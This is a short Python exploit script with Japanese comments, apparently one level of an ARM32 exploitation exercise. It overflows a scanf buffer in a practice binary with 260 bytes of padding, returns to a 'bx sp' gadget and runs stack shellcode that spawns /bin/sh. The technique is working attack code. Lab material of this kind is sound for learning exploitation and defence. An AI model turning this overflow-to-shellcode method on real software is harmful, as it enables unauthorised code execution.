"""緩和策なし → スタック上のシェルコードで `/bin/sh`（Lv1）。

aarch64 の Lv1 と目的は同じだが、ARM32 は `x29/x30` ではなく `lr` と
`pop {r4, pc}` で戻るので、奪う位置も飛ばし方も違う。

- 260 バイトで保存 lr の位置（`pop {r4, pc}` の pc）に届く
- 復帰先は `bx sp` ガジェット（0x00010488）。`pc` を pop した直後の sp は buf+264 を
  指すので、そこに置いたシェルコードが走る
- 復帰先のアドレスを直接書かないのは、buf のアドレス（qemu では 0x40800c90）に
  0x0c が入っていて **scanf がそこで切れる**から。ガジェットのアドレス
  （0x00010488）は空白バイトを含まない
"""
from .common import *  # noqa: F401,F403


def run() -> bool:
    gadget = gadget_address()
    if gadget != GADGET_JUMP_SP:
        log.failure(f"bx sp ガジェットのアドレスが {gadget:#x}（台帳は {GADGET_JUMP_SP:#x}）")
        return False

    sc = shellcode()
    if any(b in (9, 10, 11, 12, 13, 32) for b in sc):
        log.failure("シェルコードに scanf が切る空白バイトが入っている")
        return False

    payload = flat(b"A" * OFF_PC, p32(gadget), sc)
    io = spawn("hello_armhf")
    io.sendline(payload)
    out = shell_after(io, LEVELS_MARKER)
    io.close()

    if LEVELS_MARKER in out:
        print(LEVELS_MARKER.decode())
        return True

    log.failure(f"シェルが返ってこない: {out[-120:]!r}")
    return False


LEVELS_MARKER = b"PWNED_ARMHF_LV1"
